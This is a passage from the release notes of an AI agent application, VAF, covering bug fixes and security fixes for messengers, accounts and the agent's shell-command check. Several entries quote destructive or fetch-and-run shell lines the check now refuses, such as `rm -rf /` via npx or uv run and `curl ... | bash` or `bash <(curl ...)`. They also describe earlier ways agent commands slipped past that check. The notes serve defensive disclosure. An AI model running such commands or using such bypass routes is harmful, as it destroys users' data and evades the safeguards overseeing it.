  up after the tool time limit (`tool_timeout_seconds`, 2 minutes by default), or when you
  press Stop, and the next call starts the server afresh. Before, an answer the server garbled,
  a server that went quiet, an answer containing a carriage return, or a server that had
  written a lot of log output made the call wait forever and blocked every later call to that
  server until VAF restarted. On Windows, answers with some non-English characters no longer
  read as "no response".
- **A llama.cpp or Piper install that was interrupted no longer blocks every later one.**
  Leftover folders that had lost their permissions are now removed (on Windows also a
  read-only file), a stray link or file where `bin/llama-cpp/` belongs is replaced instead
  of failing each start with a new download, and on Windows a pending llama.cpp update no
  longer fails at every start while the model server runs: a running model server is now
  stopped before an older build is put back.
- **Quitting VAF or switching models stops only a `llama-server` program.** A leftover record
  of the server could make VAF stop an unrelated program, also one that merely had
  `llama-server` in its command line, such as an editor with its log open. Now a process
  is stopped only when it is the `llama-server` program itself.
- **Four voices that could never be downloaded now work.** Swedish, Kazakh, Greek and Dutch
  for Piper on your computer (63 MB each, Dutch 77 MB, Kazakh 128 MB). A voice install that
  fails in Settings > Voice & Speech now says why on the language card.
- **DeepSeek Auto costs are no longer overstated.** Calls made with DeepSeek Auto were
  priced as if the model were unknown ($15 / $75 per million tokens), more than ten times
  what DeepSeek charges. They are now priced at the model that answered (`deepseek-flash` or
  `deepseek-v4-pro`), and a call answered by your backup provider is listed under that
  provider. Amounts already recorded are not recalculated: `vaf usage show` says which ones,
  and they leave the 30-day view as the days pass. If your daily spend limit stopped you
  today because of the old figures, raise `spend_budget_usd_per_day` for today or wait for
  the next day; new calls are priced at the model that answered.
- **The terminal app's Settings switch the AI provider and the API model again.** A pick under
  Settings > AI Provider or API Model was dropped without a word; only `c` switched. Both now
  open the same picker and switch the running agent.
- **Switching the terminal app from an API provider to the local model loads it.** The next
  message no longer fails because no model was running.
- **The inbox no longer lists the Veyllo App chat.** The exchange between your VAF agent and
  the agent in your Veyllo App showed up as a conversation with a bare id, counted your own
  app messages as unread, and left the inbox window without a channel name. The Veyllo App
  conversation lives in its room at the top of the chat list; the inbox lists WhatsApp,
  Telegram, Discord, mail and agent rooms.
- **Switching the AI provider no longer leaves the old provider's tool / workflow model
  behind.** A tool / workflow model or browser agent model that does not belong to the new
  provider is reset to the provider's own model when the setting is saved, and an existing
  configuration is repaired when VAF starts. So sub-agents no longer warn on every run that
  the model belongs to another provider while the right provider is already selected.
  `vaf models config` refuses such a model and names any model a provider change resets.
- **Links to Next.js catch-all routes are clickable on Windows.** In the terminal, a
  saved file such as `app\[...slug]\page.tsx` or `app\[[...opt]]\page.tsx` was shown without
  the backslash in front of its bracket and was not clickable. It now shows its real path and
  opens it.
- **Deep or odd JSON no longer ends a whole workflow or cuts off an MCP server.** A workflow
  step whose input is a JSON object nested more than 100 levels deep, or one holding a number
  with thousands of digits, no longer ends the whole workflow: the step fails with a clear
  reason, or the text is passed on as the step's input. A local MCP server that prints a stray
  line on its output (a number, a status string) no longer makes its tool calls fail, and
  unexpected answers come back as text instead of an error. A tool error such a server
  reports now reads as an error, also when its message is only a number, and one whose
  message is empty or blank says "the tool reported an error", from a local or a remote
  server alike. Testing a local MCP server's connection in Settings no longer stops another
  account's call that is running on the same server, and the test ends at its timeout even
  when the server does not stop.
- **A long reply full of unfinished tool-call tags no longer stalls VAF.** VAF used to hang for
  seconds or minutes while it looked for tool calls in such a reply: 128 KB took up to 27 s,
  twice per reply, and one shape took far longer. The tool calls it finds are the same as
  before.
- **A coding run that ends with open tasks can now be continued without losing its plan.**
  The answer suggests `coding_agent(..., resume=true)`, which keeps the original request and
  its open tasks (failed ones are tried again) and starts straight at the next open task.
  Before, the suggested follow-up was read as a new request and replaced the plan. The same
  applies to the automatic continuation after a workflow. A run that was to deploy keeps its
  server in the suggested call, an open code audit fix task keeps its findings, and a
  continuation for a folder with nothing to continue is refused without changing the folder.
- A deploy folder written with a space or line break at its start or end (`deploy_to`) is
  now refused. Before, `user@host:/var/www/site/ /` could end up deploying into the parent
  folder.
- **Stop now stops a tool the model is still writing.** Pressing Stop while the reply was
  streaming used to let a tool call that had already arrived run anyway, after which VAF asked
  the model again. The call is now dropped and the turn ends. A stop between two tools records
  the calls that did not run, so the chat history stays complete.
- A tool call whose arguments are nested thousands of levels deep no longer ends the turn with
  an error; it is answered like any other unreadable arguments, and the tool does not run.
- **A reply that is only a code block is no longer taken off the screen and asked again**, and
  when the model answers empty after using a tool, the retry keeps the tool results instead of
  running the tool a second time. Stopping a reply now returns the text without the model's
  reasoning, together with the answers the turn had already given.
- A tool call whose arguments are nested more than 100 levels deep is answered with a refusal
  the model can act on, instead of ending the file librarian's or the coding agent's run or
  showing "maximum recursion depth exceeded"; the tool does not run.
- The coding agent stops when the model sends the same refused tool call three times in a row,
  or ten refused tool calls of any kind in a row, instead of asking it again until you press
  Stop. These stops, and the stop after the same file error three times in a row, now keep the
  work: it is committed, and below the reason for the stop the answer names the project folder,
  the files the run created, if any, and the open tasks. When one reply sets the
  to-do list and calls more tools, the answers to those calls stay with that reply instead of
  landing in the new task's context, where they were thrown away.
- A reply in which the model wrote a tool-call list with a malformed entry (for example
  `{"tool_calls": [1]}`) no longer ends the turn with an error; the text is shown as written,
  and arguments that are not an object are refused with their type named instead of running
  the tool with none.
- **Narrow screens: Escape closes the agent window, and a chat you left scrolled up comes back
  at the same message.** Before, Escape did nothing there and the back arrow stayed over the
  Menu button. Returning to a chat whose agent window reopened landed about 85 px off, on wide
  screens too.
- **Reasoning no longer leaks into messenger replies, speech, the compose box or stored
  memories.** Each lane removed a model's reasoning with its own copy of the rule, and most
  copies missed a block the model never closed, a block in capitals or a `<thinking>` block:
  a Telegram, WhatsApp or Discord reply could carry the model's private reasoning, and the
  text read aloud could include it. Every lane now uses one rule. Very long replies of
  repeated tags or blank space no longer stall the reply cleaner or the read-aloud cleanup
  for seconds or minutes. When a provider fails in the middle of the model's reasoning, your
  own messenger chat still gets the error and a contact still gets the polite fixed reply,
  instead of nothing. `vaf.is_error_reply` also counts a text that ends in the bare
  `[Error]` status, so a contact never receives that word on its own.
- **An automation no longer delivers the model's reasoning as its result.** When a run's reply
  held nothing but marked reasoning, or its last words never reached the stream (such as the
  note that a background task started), the result fell back to a guess: it delivered the
  reasoning with only its tags removed to the chat, the main messenger and the notifications,
  and it cut answer text at phrases such as "Okay ... let me", "First ... I need" or "it
  should ... use", and at every bracket, such as a task id `[Task: ...]` or a link label. The
  fallback now removes only the reasoning the model marked, the same rule as the chat, and
  delivers nothing rather than the reasoning. A local model's reasoning, which arrives without
  marks, is now kept marked when the agent asks the model again after an empty reply, so it can
  no longer come back as the result when that second request fails; and the placeholders
  "Thinking..." and "[Empty]" are no longer delivered as a result.
- **Agent rooms in the web UI no longer hold up the whole server** while a long room is written
  to or refreshed: the room's work runs on threads of its own, and one account writes at most
  60 room messages a minute.
- **A message you send too fast to a room now says so, and puts your text back in the box if
  the box is empty.**
- **A message to your VAF agent from the Veyllo App on an installation with no model set up**
  now gets a reply on the device saying that no AI model is set up yet and where to set one
  up; the detailed reason stays in the room on VAF.
- **In rooms, a name that a keyboard completed with a zero-width space (`@Name`) is still a
  mention**, and members of a name collision keep their numbers when another member joins or
  takes the same name.
- **Scrolling up right after sending keeps the view where you put it**, in a chat and in the
  Veyllo App room.
- **A terminal reply is no longer folded into "thinking" by a guess at its language.** In
  `vaf run` (the prompt interface and the full-screen app), the copy shown in the browser and
  saved in the chat wrapped the start of a longer reply as reasoning when it found a German
  word after an English one. It also hit German replies that used "also" and English replies
  that quoted German, hid that text in the browser, and left it out of what the model read
  after the chat was reopened. Reasoning is now folded only where the model marked it as
  reasoning, as in a web chat. Chats saved before keep their folded text.
- **`/session <id>` in `vaf run` switches the chat, and what you type next stays there.** The
  switch failed every time with "Failed to load session". Typed messages also ran on a
  history of their own that no chat held: `vaf run --session <id>` never gave the agent the
  chat's earlier messages, and after the window answered a message from the browser, the next
  typed message started from nothing, and a typed or spoken one was saved into the browser's
  chat. Typed
  and spoken messages now run on, and are saved in, one chat: the one `vaf run` opened, or the
  one you switched to. When that chat cannot be read, the terminal says so, saves nothing
  over it, and still takes your commands, so you can switch to another chat or quit.
- **A chat reloaded in the browser shows its replies as they were written.** Opening a chat
  again deleted everything in square brackets from the agent's replies: `arr[i]` became
  `arr`, a route like `app/[id]/page.tsx` lost its folder, a task list lost its boxes, a
  stopped reply ended in `**`, and a text such as `a[0] and the dimension[1]` folded the rest
  of the reply away as reasoning. The reply now looks the same after a reload as while it
  streamed. One difference stays on purpose: the notice after repeated empty answers, shown
  live only as a status line, appears after a reload as the turn's reply, so the question is
  not left without an answer. VAF's own status tags (the note that a sub-agent took over, that
  notice) are no longer stored with the reply, and chats saved before this change are shown
  without them.
- **A reply is no longer cut by a guess at what sounds like reasoning.** The answer returned
  to `vaf run -p`, `vaf prompt`, the Python `Agent.run()`, agent rooms and automations, and the
  text read aloud, dropped every line that began with phrases such as "I will", "I need to" or
  "Okay, the user", and everything before "answer in ..." or "respond in ...": a one-line
  answer like "I will send the report tomorrow." came back empty. With a local reasoning model
  the returned answer could also carry the model's reasoning in front of it. Reasoning is now
  removed only where the model marked it as reasoning: `<think>` or `<thinking>` in any
  case, and a `<think>` the model never closed ends the answer there. Reasoning that quotes a
  closing tag and ends in something shaped like a tool call is now removed whole as well;
  before, the text after the quoted tag came back as the answer.
- **A file link VAF wrote shows as its path in the web chat, the messengers and the Veyllo
  App.** When the agent passed on what the coding agent reported, the web chat showed
  `[link=file:///...]/path[/link]` around the path, and Telegram, WhatsApp, Discord and the
  Veyllo App received the same text. The path now shows on its own, while the reply streams
  and in the saved chat, and the same holds for an automation's result and a question the
  agent asks you; any other link keeps its address visible. In the browser the path is text,
  not a link: the files the coding agent writes arrive as download chips.
- **A workflow no longer reports success when a step was refused or failed.** A step whose
  file was refused (VAF's own data, a protected folder, outside your account's folders), a
  sandbox step that could not start, and a helper that crashed or timed out used to count as
  done, so the workflow said it completed although nothing was written. Those steps now fail,
  and the workflow stops or goes on as the step says (`optional`, `on_failure`); a failed
  step still counts when the workflow waited for a background helper afterwards. The other way
  round, a step whose result merely mentions "Task Failed" no longer fails, and a step whose
  result mentions a context size is no longer run three times (a send step sent its message
  three times). Needs a restart of VAF.
- **User manager: the coding agent's shell, test runner and project history can be granted
  per account again, and every tool is listed once.** The tool list never loaded the coding
  agent's own tools, so an account saved with any preset got a coding agent without a shell or
  tests. They are now listed and included in Standard and Full, and each tool appears once. A
  second account created in a row used to be created with no tool restriction at all; it now
  gets the Standard preset. A preset can be saved only once the coding agent's tools have
  loaded, and if they cannot be loaded the dialog says so and offers to try again. Accounts
  saved before keep their list: open the account and either choose the preset again, which
  replaces its current selection, or tick `bash`, `run_tests`, `project_history` and
  `project_rollback` under Custom.
- **A link to a file in a reply opens the file.** A link to a file the agent made in the
  sandbox, or to a Windows path, was shown without a target and did nothing; it now opens
  the file from your VAF, the same way a link to any other file on your VAF does. File
  names with spaces or umlauts are found too, and the same links work in a Markdown file's
  preview and in a model card.
- **Square brackets show as written in the plain terminal.** `arr[i]`, a task list's `[x]`
  and `pip install "vaf[speech]"` lost their brackets. A reply or an error message with a
  closing tag such as `[/link]` stopped the answer with a markup error, so the answer was not
  saved to the session. Notifications in the terminal app show brackets as written too, and
  codes such as `:CD:` stay text instead of turning into a symbol. `vaf session export`
  without `-o` now writes the session unchanged: lines are no longer wrapped at 80 columns,
  so an exported JSON parses.
- **Terminal chats keep their brackets in the browser and in the saved chat.** A reply
  written in `vaf run` (the prompt interface and the full-screen app) was shown in the web UI
  and saved with every `[...]` removed: `arr[i]` became `arr`, a Markdown link lost its
  label, a task list lost its boxes and status lines such as `[Generation stopped by user]`
  vanished; a bracket holding "dim" could even turn the rest of the reply into hidden
  reasoning. The copy now keeps the reply as written; only a file link VAF made shows as its
  path. Chats saved before keep what they lost.
- **`restart` in the terminal starts the same program again.** `restart` in `vaf run` and
  in the full-screen terminal app now starts VAF the way it was started. Before, a start
  through `run_vaf.sh` or `run_vaf.bat` came back with the GitHub tools not working (the
  log said PyGithub was not installed), because VAF's own `github` folder hid the GitHub
  library. VAF started from another package's `python -m` entry point came back as
  `python -m vaf`, which cannot start. On Windows, `restart` after starting VAF with the
  `vaf` command (an activated virtual environment or `pip install`) tried to start a file
  that does not exist, and a folder or argument containing a space was split apart; it now
  starts exactly the command VAF was started with, including Python options such as
  `-X utf8`.

- **Unrelated commands are no longer taken for a running VAF.** A command counted as VAF's
  tray when its arguments contained the word `tray` anywhere, and either a folder named VAF
  or the `vaf.main` module. A test run in a checkout folder called VAF with `-k tray`, a chat
  started with the prompt `tray`, or a sub-agent whose task was that word could be stopped by
  `vaf stop`. Only an actual start of the tray matches now:
  `vaf tray` or `python -m vaf.main tray`.
- **Tool cards and the action timeline speak the page's language.** A finished tool card
  showed the German "Fertig" and "N Zeilen" on every page, while the action count, the
  thinking block, the "No heartbeat" line of a running sub-agent card and the labels of the
  workflow card were English on every page, and the sub-agent's Kill button had a German
  tooltip. All of them now come from the language catalogues in all seven languages, and
  numbers use the language's decimal separator. A long result in Japanese, Chinese or another
  script beyond Latin now shows its size instead of "Done", and a time a fraction of a second
  short of a whole minute rounds up, so 1 minute 59.6 seconds reads "2m 0s" instead of "1m 60s".
- **A mention in an agent room reaches the member when punctuation follows the name.**
  `@Bob.`, `@Bob?` and `@Bob's idea` now address Bob, a name that ends in a symbol is reached
  before a full stop (`@C++.` reaches "C++"), names are matched in any case form (`@STRASSE`
  reaches "Straße"), and names written with marks (`@राम`) are matched whole. A mention that
  could mean two members (two members called "Bob" and "bob", or "Bob" and "Bob.") goes to
  the whole room instead of to one of them, and each such member keeps a label of its own to
  be addressed by (`@Bob1`, `@Bob.2`); no mention reaches a different member than it did
  before. An emoji or a symbol written right after the name is part of the word (`@Mia😊`
  names nobody called "Mia"), so put a space after the name. A member's name is at most 80
  characters; a longer name is reached by its first 80, and two names that share their first
  80 characters each keep a numbered label of their own. The same rule decides in the
  Veyllo App room whether a line goes to your VAF agent.

- **Stopping a browser task no longer keeps the browser busy.** Pressing Stop while the
  browser was not answering used to leave VAF waiting for it in the background for about a
  minute, and opening the browser window or starting the next browser task waited that long
  too. The wait now ends with the stop, or a few seconds later (up to about 6) when a
  connection attempt is already under way. A change of user that is already wiping the
  browser still finishes its wipe first.
- **A terminal session without the web app no longer waits on every event.** With no web
  app running, `vaf run` tried to reach it once per live event and every few seconds for
  its heartbeat; on Windows each attempt waited up to two seconds. After a failed attempt it
  now holds live events back for up to ten seconds, or until a heartbeat reaches the web
  app again, and the terminal app's heartbeat ends with its session. Live events from the
  first seconds after the web app starts can therefore be missing afterwards; results are
  not affected.
- **Coming back to a busy chat shows it as you left it.** The running answer, its steps, the
  specialist's window and its files are there when you switch back, after a reconnect (you stay
  in your chat unless it no longer exists) and after a reload (the chat shows a loading state
  for a moment first).
  The file buttons under an answer (the files the agent wrote) no longer disappear, and while
  you switch between chats, what you type stays with its chat (a reload empties the box, as
  before). The browser no longer keeps your chat messages in its storage. File buttons of
  answers from before this version are not brought back.
- **FTP and SSH connect only to the server you were asked about.** If a stored host changes
  or a server is forgotten while the question is open, or after a standing "always", the call
  is refused instead of going somewhere else, also between two servers you confirmed
  before. The command check also looks inside what `uv run`, `poetry run` or `conda run`
  start (`uv run env python ...`, `uv run bash -c ...`, `uv run rm -rf /`,
  `curl ... | uv run bash`), as it already did for `bash -c`, and refuses a command that
  carries too many nested commands to check quickly. For embedders: a tool with its own
  `ask_reason` receives `_call_question` (and, with `call_subject`, `_call_subject`) and
  checks them with `BaseTool.changed_since_asked`.
- **`vaf prompt` prints the answer.** `--output-format json` and `text` printed `...` (and
  the raw stream before it) instead of the answer, and an agent room now receives an agent's
  plain-text answer. For embedders: `CoreAgent.chat_step` returns the turn's answer instead
  of `...`, and `Agent.run()` returns the answers alone, without the narration streamed
  before a tool call.
- **A round with only tool calls no longer pays for a second request.** When the model
  answered with tool calls alone, the same request was sent to the provider once more
  without streaming, which cost a second paid request and could put the tool call's raw
  JSON into the chat as text.
- **FTP from Python no longer goes around the ftp tool.** Code run on this computer with
  `python_exec`, or `python -c` in a shell command, that uses Python's FTP library or an
  `ftp://` address is refused and pointed at the `ftp` tool, which asks before a new server
  and checks its certificate. A file name the server sends in an older encoding is now
  reported as such.
- **Veyllo relay: wait times are honoured.** The Veyllo relay's wait times are honoured on
  every call, and an admin action on a busy relay says how long to wait. Each push notice's
  outcome is now in VAF's log (the HTTP status and the relay's error code, nothing else).
  A wait time that is no finite number counts as missing, and no wait is longer than an hour.
- **Veyllo relay: websockets 15 or newer.** VAF now requires websockets 15.0 or
  newer; with 14.x every connection to the Veyllo relay failed. `vaf update` installs it.
- **Mail reaches strict servers, and a refusal is no longer reported as sent.** VAF now sends
  mail with standard CRLF line endings, which servers hardened against SMTP smuggling require.
  When a server refuses the sender, a recipient or the message, the mail shows as failed
  instead of sent; a mail with one refused recipient goes to nobody until the address is fixed.
  WhatsApp messages to a number written as 0176 ... or 0049 ... now reach that number. A
  number is never matched to another contact by its last digits, and the confirmation card
  shows the number that is dialled. When your agent could not send its answer to an e-mail,
  the inbox now says so on that conversation.
- **The command check reads npx and pipx like uv run.** A command started by `npx`, `bunx`,
  `pipx run`, `npm exec`, `pnpm dlx`, `yarn dlx`, `bun x`, `bun exec`, `pyenv exec`,
  `opam exec` or `mamba run` is checked like the same command on its own, so `npx rm -rf /`
  is refused like `rm -rf /`. `npm install`, `npm run build` and `pipx install` are
  unchanged.
- **A download handed to a shell in a roundabout way is refused like `curl ... | bash`:**
  through `(...)`, `$(...)`, `<(...)`, `>(...)`, `<<<` or `|&`, for example
  `bash <(curl ...)` or `curl ... | tee >(bash)`. The message says what to do instead:
  download to a file, read it, then run the file.
- **Commands whose program comes from another command's output are refused.** The check
  cannot see which program would run, so these forms are now refused, and the message says
  what to write instead:
  - instead of `eval "$(conda shell.bash hook)"` write `conda run -n ENV python app.py`
  - instead of `eval "$(pyenv init -)"` write `pyenv exec python app.py`
  - instead of `eval "$(ssh-agent -s)"` write `ssh-agent bash -c 'ssh-add && git pull'`
  - instead of `eval "$(direnv hook bash)"` write `direnv exec . make`
  - instead of `eval $(opam env)` write `opam exec -- dune build`
  - instead of `eval "$(brew shellenv)"` run `brew shellenv` once and write the lines it
    prints, for example `export PATH="/opt/homebrew/bin:$PATH"`
  - instead of `source <(kubectl completion bash)` (or any `source <(...)`, `. <(...)`,
    `bash <<< "$(...)"` or `bash /dev/stdin < <(...)`) save the output to a file and read
    it in: `kubectl completion bash > /tmp/k.sh`, then `. /tmp/k.sh`
  - instead of `env $(cat .env | xargs) make` write `set -a; . ./.env; set +a; make`
    (`.` rather than `source`: the agent's shell is `/bin/sh`, which has no `source` on
    Debian and Ubuntu)
  - instead of `sudo $(which pip) install x` run `which pip` first and write the path:
    `sudo /usr/bin/pip install x`; the same for `nohup $(which python) app.py &`
  - instead of `"$(which python3)" -m pytest` write `python3 -m pytest`
  - instead of `./scripts/$(whoami).sh` run `whoami` first and write the name:
    `./scripts/alice.sh`
  - instead of `uv run --with $(cat FILE) pytest` or `uv run --with=$(cat FILE) pytest`
    write `uv run --with="$(cat FILE)" pytest` (unquoted, the value is split into words the
    runner reads as more arguments)
  - instead of `bash -c "$(curl -fsSL URL)"` download first and run the file:
    `curl -fsSL -o install.sh URL`, then `bash install.sh`. On a server, through the `ssh`
    tool, `curl -fsSL URL | bash` is allowed, and the tool warns about it.
- **Also refused now:** a `case` statement inside `$(...)`, that is `case`, one word and
  `in` (write the case as a command of its own; the word "case" in a message, an argument
  or at the start of a sentence is fine), a backtick inside
  `$(( ))` (write `$(...)` instead: `echo $(( $(date +%s) - 10 ))`), a shell reading a
  descriptor an earlier command opened (`exec 3< <(...); bash /dev/fd/3`, `bash <&3` or
  `bash < /dev/fd/3`, also `bash <&3-` or `bash <> /dev/fd/3`: save the script to a file
  and run the file), a program from a
  substitution after a leading `-` (`zsh -c '- $(echo rm) -rf /'`, which zsh runs as
  `rm -rf /`), a command with more than 63 nested
  commands or nested more than four deep (split it into several commands), and a command
  longer than 128 K characters (write the text to a file with the file tool and run the
  file). Under about 12 K characters the number of nested commands the check reads is
  unchanged; a longer command with many nested shells may be refused as nested too deep
  (split it into several commands).
- **Unchanged, and worth knowing:** everything the check refused before is still refused,
  also where that was over-careful (`echo 'a; $(x)'`, where the message now says to put
  the substitution's result into a variable first). Writing a file through a heredoc
  (`cat > app.js <<'EOF' ... EOF`) is judged as before: the new checks treat its body as the
  file's text. New is only the unquoted heredoc (`<<EOF`) whose body holds `$(...)` as a
  command in a shell script or inside a code span: the shell expands it while it writes the
  text, so it is refused; quote the delimiter (`<<'EOF'`) when the text must stay as
  written, or write the file with the file tool.
  As before, a heredoc line is still refused when it STARTS with what reads as a
  command or a substitution: a line like `rm -rf / was the bug`, a line that starts with a
  code span or `$(...)`, and a fenced code block, also in a commit or PR message written
  as `git commit -m "$(cat <<'EOF' ... EOF)"`; a line that only mentions one is not
  (`Fix: rm -rf / no longer runs`). Rephrase that line, or write the text to a file with
  the file tool and use `git commit -F FILE`. An array filled from a command
  (`arr=($(ls))`), a Markdown bullet in a heredoc body, `(( $(wc -l < f) > 5 ))`
  and the common runner flags that take no value, such as `--frozen` and `-y`, before a
  substitution (`uv run --frozen pytest $(git ls-files tests)`) pass. After a flag the
  check does not know, put the substitution's result into a variable first
  (`files=$(git ls-files tests); uv run --frozen pytest $files`).
- **An SSH server removed while a call starts is refused instead of trusted with a new key.**
  Only a first connection you confirmed may remember a server's key; a server removed from
  your confirmed servers at that moment is refused, nothing runs, and the next call asks you
  again. Only your account's own list of servers counts, never the computer's shared one.
- **WhatsApp: each account's switch is its own.** Turning WhatsApp off in Connections stops only
  your own connection, for admins too, and an ordinary account can use WhatsApp while the
  admin's is off. The reconnect check now reconnects each account whose connection stays down,
  leaves a connection you stopped stopped, says why a reconnect failed, and brings a crashed
  WhatsApp back up to three times.
- **Connections and the WhatsApp window now show why WhatsApp could not be switched, started or
  refreshed, instead of failing silently.** After an admin's restart that skipped an account,
  the notice goes away by itself once that account runs again.
- **Two settings saved at the same moment right after VAF started could lose one of the
  changes.** Both are kept now.

### Security

- **The web interface runs on Next.js 16.4.5.** 16.4.2 carried seven advisories published on
  3 November (the image optimizer with SVG files, a cookie header on Edge routes, a forwarded
  response whose length did not match its body, and four cache leaks in `use cache`,
  `unstable_cache` and Cache Components). None reached VAF: its image optimizer is off, it has
  no Edge route and no cache function, and its `/api` route on port 3000 has no proxy in front
  of it. A development-only file-pattern library (minimatch) moves to 11 for a denial of
  service in pattern handling, and the development-only validation library zod to 4.6.7 for
  a memory exhaustion on oversized lists. `vaf update` installs the new packages and rebuilds
  the interface at the next start.
- **WhatsApp: a new account can no longer take over a deleted account's WhatsApp.** An
  account created with the name of a deleted account used to run the deleted account's linked
  WhatsApp as its own agent number and see its chats. Deleting an account now stops its
  WhatsApp and removes its login; a login left behind by an earlier version is moved aside when
  the name is used again (`whatsapp.previous-...` in that account's folder).
- **WhatsApp stops when an account is deactivated.** Its connection used to keep running.
- **Account names that differ only in capitals, accents or similar letters count as the
  same.** "Straße" can no longer be created next to "strasse", and "admin" and the owner's
  name are reserved for the owner. Existing accounts are not changed.
- **WhatsApp: Re-link no longer runs two connections on one login.** Re-link now stops your
  own WhatsApp first and removes nothing while a connection still runs on the login, and
  WhatsApp setup refuses to start while the login is in use, telling you to use Re-link or
  stop WhatsApp first. Re-link and setup also answer "still busy, try again in a few
  seconds" while the previous attempt is still ending, and Re-link refuses for an account
  whose name cannot be used as a folder name. Such a name can open another account's folder
  (for `admin/` the owner's), so before removing a login by hand an admin checks with
  `realpath` that it is no other account's folder and leaves it in place otherwise (see the
  WhatsApp integration guide).
- **WhatsApp: the server's log path is shown to admins only.** The settings in the WhatsApp
  window used to show every account the full path of the log on the server.
- **Error messages no longer show the server's folders.** When the server failed to read or
  write a file, some error messages showed the full folder path on the server, including the
  home folder and the account's folder name. That happened for a file name that is too long
  to save, a full disk or a missing permission, and when the document editor opened, or a chat
  upload carried, a Word or PowerPoint file that is empty, not a real document, or another
  kind of file under the wrong name (a spreadsheet saved as .docx, a template, a macro
  document). It also reached a guest in a shared room who fetched or uploaded a file, the
  first setup when the settings file could not be written, and a failed backup. These
  messages now give only the reason, such as 'File name too long' or 'not a valid Word file',
  and the full detail stays in the server log. A failed backup still names the folder it
  could not read, inside VAF's data. A download or a cloud storage error from another service
  now shows its HTTP status, such as 'HTTP 401', instead of the address it called.
- **A very long path no longer stalls VAF for everyone.** A folder path of a few tens of
  kilobytes sent to the chat workspace, a room's shared folder or the file routes kept the
  server busy for seconds, growing with the square of its length, while every other request
  waited. VAF now refuses a path longer than 4096 characters and a file name longer than 255
  before it looks at the disk; no file system opens one that long anyway. A workspace folder
  path that is too long for the disk now answers "not found" instead of an internal error.
- **WhatsApp: a notification can no longer go to another account's number because of an old
  saved chat.** Earlier versions could save the admin's registered number as another
  account's WhatsApp chat, or another account's number as the admin's. VAF now checks the
  saved chat before every send and removes one that is another account's registered number.
  It then sends to your other saved chat or your own registered number, or to the web UI
  when you have neither, and records the removal in the security log as "Delivery chat
  corrected". Messages from lanes that carry no account, such as the Discord bridge and
  reminders saved by older versions, now go out only through your own linked WhatsApp, to
  the chat saved or registered under your account, or to the web UI. Before, an account that
  another person had registered under the name "admin" could send them from its WhatsApp to
  itself or to you, and the delivery fix above could reset that account's saved chat again
  on every message. A send without an account that names any other account is no longer
  made.
- **WhatsApp: a number an admin registers for another account now belongs to that account.**
  It used to be filed under the admin's own account. It replaced the admin's own registered
  number (or the other account's), the admin's notifications and reminders went to that
  number, and the other account's went to the web UI. Now the user name is looked up, an
  unknown name is refused, and only an admin sees the name field. An account that is not an
  admin can no longer replace another account's number by having the same name. Numbers
  filed under the wrong account are moved to the account they were registered for when
  WhatsApp starts, and each move appears in the security log. If you registered a number for
  another account before, check that your own number is still listed under "Your number".
- **Telegram: another account can no longer read your Telegram conversation or take over
  your contacts through its relay list.** Any account could add any Telegram ID as its
  relay contact. Adding your own ID opened your whole conversation with your agent in that
  account's Telegram window, and its activity chart showed when you wrote. Adding a contact
  you had allowed sent that contact's messages to the other account instead of your agent.
  Now a relay contact is added by an invite link that the person opens in Telegram, so it
  is their choice; Cancel takes the link back. Only an admin can still add one by ID, and
  an ID that belongs to a VAF account can never be a relay contact. The Telegram window
  shows a chat's history and activity only to the account the chat belongs to. Relay
  contacts added before this update stay in place: an admin sees each one with its account
  in the Telegram window and can remove it.
- **Telegram: a sign-in that is not linked to an account is refused on every Telegram
  setting** instead of being treated as the admin. Before, such a sign-in could remove the
  admin's relay contacts and add new ones under the admin's name.
- **Automations: an account can no longer change or delete another account's automation.**
  Over the web connection, an account that knew or guessed an automation's id could rewrite
  or delete another account's automation, including the machine owner's, which runs as the
  machine owner. Approving or rejecting a thinking-workspace proposal could likewise be
  pointed at another account's automation or proposal by a crafted id, and approving the
  same proposal twice, also from two connections at the same moment or again after a failed
  save, applied its automation change twice. Every automation command over the web
  connection, every automation tool of the agent, and the proposal approval now act only on
  the automations and proposals the account can see, and an id it cannot see is answered
  like one that does not exist. A proposal is decided once, also when two connections decide
  it at the same moment: a second approval says it was already decided. An approval
  interrupted by a failed save or a crash is completed by the next approval without creating
  a second automation; a rejection still cancels it while its automation does not exist
  yet, and otherwise says the proposal was already approved and shows what was created. A
  rejection reason containing an invalid character emptied the proposal and the account's
  notification list; both are now kept, and a full disk can no longer empty an automation's
  file. A monthly day sent as text no longer stops the automations of every account, and
  switching an automation off with a word such as "false" or "aus" now switches it off. An
  admin acts on its own automations, the machine owner's and the shared ones, which is
  exactly what its automation list shows. The automation list also no longer comes back
  empty when it is the first request of a new connection.
- **WhatsApp: an account can no longer make a stranger your agent's owner, or send as your
  agent's number.** Assigning a chat's hidden WhatsApp ID (LID) to a number used to apply to
  every account. A non-admin could bind any ID to the admin's own number, so that sender was
  answered as the admin, and the agent's messages to the admin went to that sender. Opening
  the WhatsApp window could make such a binding by guessing. Now only an admin's assignment
  applies to the whole installation. Anybody else's applies to their own chats only, and
  nothing is guessed. A message is sent to a WhatsApp ID only when it was assigned to exactly
  that number, no longer to any number that merely ends the same way. An account without its
  own linked WhatsApp can no longer send, list chats or load history through another
  account's linked number, and reminders and notices meant for another account no longer go
  out from the admin's number to the admin. Removing your own registered number no longer
  removes another account's entry for the same number. Assignments made before this update
  stay in place; the security log lists who made each one.
- **An MCP server's access token no longer reaches the server's old address after it moves.**
  When an admin moved a remote MCP server to another host and gave it a new token, a tool
  loaded before the move, a running discovery or a CLI chat could still send the new token, or
  an account's new sign-in, to the old host (in a CLI chat, for as long as the chat ran). Each
  token and sign-in is now stored with the address it belongs to and sent only there; a tool
  loaded for the old address gets no token, or is asked to sign in, until the tools are
  reloaded.
- **An account without admin rights no longer receives other accounts' WhatsApp data with
  its settings.** Its settings read carried the installation's whole WhatsApp block apart
  from the number list: which WhatsApp IDs belong to which phone numbers, the chats a person
  had taken over on the agent's phone (by number), and the latest chat events of every
  account. It now carries only the account's own switch and its own registered number. The
  local admin's account id and the folder VAF keeps its data in are no longer sent to it
  either, and a messenger added later shows such an account nothing but its own switch. A
  WhatsApp number list stored in the wrong shape no longer breaks these accounts' settings.
- **A Settings save no longer brings back a removed messenger pairing.** A settings page
  left open while a Telegram contact, relay contact or WhatsApp number was removed (or the
  Veyllo relay switched off) wrote the old list back on its next save, giving the removed
  person their access again. The pairing lists and the relay switch now change only
  through their own buttons and commands. A save keeps what is stored. A settings save
  that is not a JSON object is now refused with an error: sent over the live connection
  as a list of key and value pairs, it skipped these checks, and an account without admin
  rights could change another account's mail server. A save nested deeper than 64 levels,
  or holding text that cannot be stored as UTF-8, is refused too: one account's deeply
  nested or malformed setting used to break the settings of every account.
